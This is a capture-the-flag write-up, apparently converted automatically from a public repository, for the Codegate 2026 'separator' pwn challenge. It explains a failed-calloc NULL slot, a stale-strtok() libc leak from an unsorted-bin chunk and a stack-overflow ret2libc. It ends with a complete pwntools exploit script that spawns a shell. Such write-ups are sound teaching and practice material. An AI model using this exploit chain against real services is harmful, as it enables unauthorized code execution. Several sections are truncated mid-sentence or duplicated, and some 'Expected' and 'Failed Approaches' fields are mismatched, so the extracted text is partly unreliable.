# pwn/separator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C6F48F18BECF336`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: pwn/seperator.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/seperator.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge is a small menu-driven pwnable that gives us three actions: 1. store a sentence on the heap 2. split a stored sentence with strtok() 3. exit after entering a final comment The solution is built from two separate bugs that fit together very cleanly. The first bug is in the heap logic. The program stores heap pointers in a global sentences array and tracks whether a slot is active with a second global array named setted_sentence. The interesting detail is that the program marks a slot as active even if calloc() fails and returns NULL. Later, the split function passes that NULL pointer into strtok(), which makes strtok() continue from its old internal saved pointer. That lets us turn stale strtok() state into a libc leak. The second bug is in the exit path. When the program asks for a final comment, it reads 0x100 bytes into a stack buffer that is only 0x20 bytes long. Once w

## Concept

This challenge is a small menu-driven pwnable that gives us three actions: 1. store a sentence on the heap 2. split a stored sentence with strtok() 3. exit after entering a final comment The solution is built from two separate bugs that fit together very cleanly. The first bug is in the heap logic. The program stores heap pointers in a global sentences array and tracks whether a slot is active with a second global array named setted_sentence. The interesting detail is that the program marks a slot as active even if calloc() fails and returns NULL. Later, the split function passes that NULL pointer into strtok(), which makes strtok() continue from its old internal saved pointer. That lets us turn stale strtok() state into a libc leak. The second bug is in the exit path. When the program asks for a final comment, it reads 0x100 bytes into a stack buffer that is only 0x20 bytes long. Once w

## Objective

Reproduce the documented solution for pwn/separator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Use a failed allocation to create a slot that is marked valid but contains a NULL pointer
- 2. Use a failed allocation to create a slot that is marked valid but contains a NULL pointer (command 2)
- 2. Use a failed allocation to create a slot that is marked valid but contains a NULL pointer (command 3)
- 3. Make `strtok()` save a pointer into a chunk that will later contain libc pointers

## Tools

python, pwntools

## Phases

### analysis: 2. Use a failed allocation to create a slot that is marked valid but contains a NULL pointer

The first half of the primitive comes from set_sentence(). The function does three things in a row: 1. sentences[idx] = calloc(size, 1) 2. read(0, sentences[idx], size) 3. setted_sentence[idx] = 1 There is no check between those steps. If calloc() fails, then sentences[idx] becomes NULL, but the code still tries the read() and still marks the slot as active. On Linux, read(0, NULL, huge_size) does not magically succeed, but it does fail immediately with EFAULT instead of crashing the process. Th

```c
strtok(sentences[idx], sep)
```

**Expected:** returns NULL.

**Fallback:** If calloc() fails, then sentences[idx] becomes NULL, but the code still tries the read() and still marks the slot as active.

### analysis: 2. Use a failed allocation to create a slot that is marked valid but contains a NULL pointer (command 2)

The first half of the primitive comes from set_sentence(). The function does three things in a row: 1. sentences[idx] = calloc(size, 1) 2. read(0, sentences[idx], size) 3. setted_sentence[idx] = 1 There is no check between those steps. If calloc() fails, then sentences[idx] becomes NULL, but the code still tries the read() and still marks the slot as active. On Linux, read(0, NULL, huge_size) does not magically succeed, but it does fail immediately with EFAULT instead of crashing the process. Th

```c
strtok(NULL, sep)
```

**Expected:** returns NULL.

**Fallback:** If calloc() fails, then sentences[idx] becomes NULL, but the code still tries the read() and still marks the slot as active.

### analysis: 2. Use a failed allocation to create a slot that is marked valid but contains a NULL pointer (command 3)

The first half of the primitive comes from set_sentence(). The function does three things in a row: 1. sentences[idx] = calloc(size, 1) 2. read(0, sentences[idx], size) 3. setted_sentence[idx] = 1 There is no check between those steps. If calloc() fails, then sentences[idx] becomes NULL, but the code still tries the read() and still marks the slot as active. On Linux, read(0, NULL, huge_size) does not magically succeed, but it does fail immediately with EFAULT instead of crashing the process. Th

```python
(1 << 64) - 1
```

**Expected:** returns NULL.

**Fallback:** If calloc() fails, then sentences[idx] becomes NULL, but the code still tries the read() and still marks the slot as active.

### analysis: 3. Make `strtok()` save a pointer into a chunk that will later contain libc pointers

Now we need to decide what stale pointer strtok() should resume from. We want it to resume from a freed heap chunk whose user area gets overwritten with allocator metadata. If that metadata contains libc pointers, printing it as a string will leak libc. The unsorted bin gives us exactly that. When a chunk is too large for tcache and gets freed, glibc links it into the unsorted bin. The freed chunk's user area begins with the bin linkage pointers, fd and bk, and those pointers point into the allo

```python
set_sent(0, 0x500, b"\x00" + b"a" * (0x500 - 1))
set_sent(1, 0x18, b"b" * 0x18)
sep_sent(0, b"Z")
```

**Expected:** gives us exactly that.

### analysis: 4. Resume `strtok()` from that stale pointer

Now we combine the two halves of the primitive. We create a failed-allocation slot and then split it: The first line makes slot 2 look valid to the program even though its pointer is NULL. The second line reaches separate_sentence(2), passes the setted_sentence[2] check, and calls: because sentences[2] is NULL. At this moment, strtok() resumes from the saved pointer left behind when we split slot 0. But slot 0 has already been freed into the unsorted bin, so the bytes at that location are no lon

```python
set_sent(2, (1 << 64) - 1)
sep_sent(2, b"Z")
```

### analysis: 4. Resume `strtok()` from that stale pointer (command 2)

Now we combine the two halves of the primitive. We create a failed-allocation slot and then split it: The first line makes slot 2 look valid to the program even though its pointer is NULL. The second line reaches separate_sentence(2), passes the setted_sentence[2] check, and calls: because sentences[2] is NULL. At this moment, strtok() resumes from the saved pointer left behind when we split slot 0. But slot 0 has already been freed into the unsorted bin, so the bytes at that location are no lon

```c
strtok(NULL, "Z")
```

### analysis: 4. Resume `strtok()` from that stale pointer (command 3)

Now we combine the two halves of the primitive. We create a failed-allocation slot and then split it: The first line makes slot 2 look valid to the program even though its pointer is NULL. The second line reaches separate_sentence(2), passes the setted_sentence[2] check, and calls: because sentences[2] is NULL. At this moment, strtok() resumes from the saved pointer left behind when we split slot 0. But slot 0 has already been freed into the unsorted bin, so the bytes at that location are no lon

```c
printf("Token 0: %s\n", tok);
```

### analysis: 5. Convert the leak into a libc base

The leaked pointer is not the base of libc. It is a pointer into the allocator's main_arena region. Using the provided libc locally, we can measure the exact offset very easily: 1. run the binary with the shipped libc.so.6 2. trigger the leak once 3. read the real libc base from /proc//maps 4. subtract the base from the leaked pointer That difference is stable: So the base calculation is simply: This is the moment where the exploit transitions from heap work to code execution. Once we know libc

```python
0x203b20
```

### analysis: 5. Convert the leak into a libc base (command 2)

The leaked pointer is not the base of libc. It is a pointer into the allocator's main_arena region. Using the provided libc locally, we can measure the exact offset very easily: 1. run the binary with the shipped libc.so.6 2. trigger the leak once 3. read the real libc base from /proc//maps 4. subtract the base from the leaked pointer That difference is stable: So the base calculation is simply: This is the moment where the exploit transitions from heap work to code execution. Once we know libc

```python
libc.address = leak - 0x203b20
```

### analysis: 6. Use the final comment overflow as a standard ret2libc

The final menu option asks for a comment and then reads 0x100 bytes into a 0x20-byte stack buffer. Because the function uses a normal stack frame, the offset to the saved return address is straightforward: 0x20 bytes to fill the buffer 0x8 bytes to overwrite saved rbp saved rip starts at offset 0x28 So the final payload is: The extra ret before system is used to keep the stack aligned on systems that care about movaps alignment. After sending this payload, the program returns into libc, runs sys

```python
payload  = b"A" * 0x28
payload += p64(pop_rdi)
payload += p64(bin_sh)
payload += p64(ret)
payload += p64(system)
```

**Expected:** returns into libc, runs system("/bin/sh"), and gives us a shell.

### exploitation: Final Solve

Run it from the challenge directory with: Note: this will launch a shell after exploit. Show the flag with cat ./flag.

```python
#!/usr/bin/env python3
from pwn import *
import os

context.arch = "amd64"
context.log_level = os.environ.get("LOG", "info")

HOST = os.environ.get("HOST", "{target_ip}")
PORT = int(os.environ.get("PORT", "1338"))
CMD = os.environ.get("CMD")

# The freed 0x510 chunk lands in the unsorted bin, so the stale strtok() walk
# prints a main_arena pointer from the chunk metadata.
MAIN_ARENA_LEAK = 0x203B20
SYSTEM = 0x58740
BIN_SH = 0x1CB42F
POP_RDI = 0x10F75B
RET = 0x2882F

def start():
    return remote(HOST, PORT)

def set_sent(io, idx, size, data=b""):
    io.recvuntil(b"> ")
    io.sendline(b"1")
    io.recvuntil(b"Enter sentence index (0-2): ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"Enter sentence size: ")
    io.sendline(str(size).encode())
    io.recvuntil(b"Enter sentence: ")
    if data:
        io.send(data)

def sep_sent(io, idx, sep):
    io.recvuntil(b"> ")
    io.sendline(b"2")
    io.recvuntil(b"Enter sentence index (0-2): ")
    io.sendline(str(idx).encode())
    io.recvuntil(b"Enter separator: ")
    io.send(sep)

def build_rop(libc_base):
    return flat(
        b"A" * 0x28,
        libc_base + POP_RDI,
        libc_base + BIN_SH,
        libc_base + RET,
        libc_base + SYSTEM,
    )

def main():
    io = start()

    set_sent(io, 0, 0x500, b"\x00" + b"a" * (0x500 - 1))
    set_sent(io, 1, 0x18, b"b" * 0x18)
    sep_sent(io, 0, b"Z")

    set_sent(io, 2, (1 << 64) - 1)
    sep_sent(io, 2, b"Z")

    io.recvuntil(b"Token 0: ")
    leak = u64(io.recvline().rstrip(b"\n").ljust(8, b"\x00"))
    libc_base = leak - MAIN_ARENA_LEAK
    log.info("libc leak = %#x", leak)
    log.info("libc base = %#x", libc_base)

    io.sendline(b"3")
    io.recvuntil(b"Any comments? ")
    io.sendline(build_rop(libc_base))

    if CMD:
        io.sendline(CMD.encode())
        print(io.recvrepeat(2.0).decode("latin-1", "ignore"), end="")
        io.close()
        return

    io.interactive()

if __name__ == "__main__":
    main()
```

**Expected:** Show the flag with cat .

### exploitation: Final Solve (command 2)

Run it from the challenge directory with: Note: this will launch a shell after exploit. Show the flag with cat ./flag.

```bash
python3 ./solve.py
```

**Expected:** Show the flag with cat .

## Failed Approaches / Negative Results

- sentences[idx] == NULL
- setted_sentence[idx] == 1

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `pwn/seperator.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/pwn/seperator.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
